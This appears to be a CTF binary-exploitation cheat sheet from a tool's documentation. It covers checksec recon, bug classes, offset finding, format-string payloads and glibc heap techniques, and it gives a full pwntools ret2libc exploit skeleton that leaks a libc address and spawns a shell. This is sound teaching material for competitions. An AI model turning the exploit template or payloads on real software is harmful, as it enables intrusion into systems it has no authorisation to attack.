# Pwn (binary exploitation)

## Recon

```bash
file ./chal
checksec --file=./chal         # RELRO, canary, NX, PIE
strings -n 6 ./chal | less
ldd ./chal                     # bundled libc? patch it with patchelf
```

[Pwn → Binary info](#/pwn) shows all of this at once.

| Protection | Off means | On means |
|---|---|---|
| NX | Shellcode on the stack works | ROP / ret2libc |
| Canary | Plain stack overflow | Leak it (format string), brute-force it in forking servers, or overwrite something else |
| PIE | Fixed addresses for gadgets and the GOT | Leak a code pointer first |
| Full RELRO | GOT overwrite possible | Target hooks, return addresses or FSOP instead |

## Decide the bug

- `gets`, `scanf("%s")`, `read(0, buf, 0x100)` into a small buffer → **stack overflow**
- `printf(user_input)` → **format string** (leaks with `%p`, writes with `%n`)
- `malloc`/`free` menus (add/edit/delete/show) → **heap** (UAF, double free, tcache poisoning)
- An array index from the user without bounds checks → **out-of-bounds read or write**
- Signed/unsigned size checks → **integer overflow**

## Stack overflow workflow

1. Find the offset: `cyclic 200` → crash → `cyclic -l <value>`. [Pwn → Cyclic & pack](#/pwn) does both.
2. Decide the target:
   - A **win function** exists → `ret2win` (add a `ret` gadget for stack alignment on x86-64)
   - NX is off → shellcode
   - Otherwise → **ret2libc**: leak `puts@got` via `puts@plt`, compute the libc base, then call `system("/bin/sh")` or use a `one_gadget`
3. Gadgets: [Pwn → ROP gadgets](#/pwn), or `ROPgadget --binary ./chal | grep 'pop rdi'`.
4. Test locally with the provided libc, then remotely.

## pwntools skeleton

[Pwn → Exploit template](#/pwn) generates this, filled in for your binary.

```python
from pwn import *
elf = context.binary = ELF('./chal')
libc = ELF('./libc.so.6')
p = remote('host', 1337) if args.REMOTE else process(elf.path)

offset = 72
rop = ROP(elf)
rop.puts(elf.got.puts); rop.call(elf.sym.main)
p.sendlineafter(b'> ', b'A'*offset + rop.chain())
leak = u64(p.recvline().strip().ljust(8, b'\0'))
libc.address = leak - libc.sym.puts
log.success(f'libc @ {hex(libc.address)}')

rop = ROP(libc)
rop.raw(rop.find_gadget(['ret'])[0])     # stack alignment
rop.system(next(libc.search(b'/bin/sh\0')))
p.sendlineafter(b'> ', b'A'*offset + rop.chain())
p.interactive()
```

Run it with `python3 x.py` (local) or `python3 x.py REMOTE`.

## Format strings

- Leak: `%p.%p.%p...`, or `%7$p` to read the 7th argument directly. Find your buffer's index with `AAAAAAAA%6$p`.
- Write: `fmtstr_payload(offset, {elf.got.exit: elf.sym.win})`.

## Heap quick reference (glibc)

- Find the libc version: `strings libc.so.6 | grep 'GNU C Library'`. Keys and protections differ by version.
- tcache (2.26+): double free → overlapping chunks → tcache poisoning. 2.32+ adds **safe-linking**: `ptr ^ (addr >> 12)`.
- `__malloc_hook` and `__free_hook` were removed in 2.34. Use FSOP / `_IO_list_all`, `exit` handlers or the stack instead.
- gef: `heap bins`, `heap chunks`, `vis_heap_chunks` (in pwndbg).

## Debugging

```bash
gdb -q ./chal            # gef is loaded: checksec, vmmap, telescope $rsp, pattern create
```

In Python: `gdb.attach(p, 'b *main+42\nc')`, or start with `gdb.debug(elf.path, ...)`.

## Tips

- Remote crashes but local works? Check the libc version, stack alignment (`movaps`), and buffering (use `sendlineafter`, not timing).
- Kernel and Windows pwn are rare in jeopardy CTFs. Check the attachments for `bzImage` / `.sys` before assuming userland.
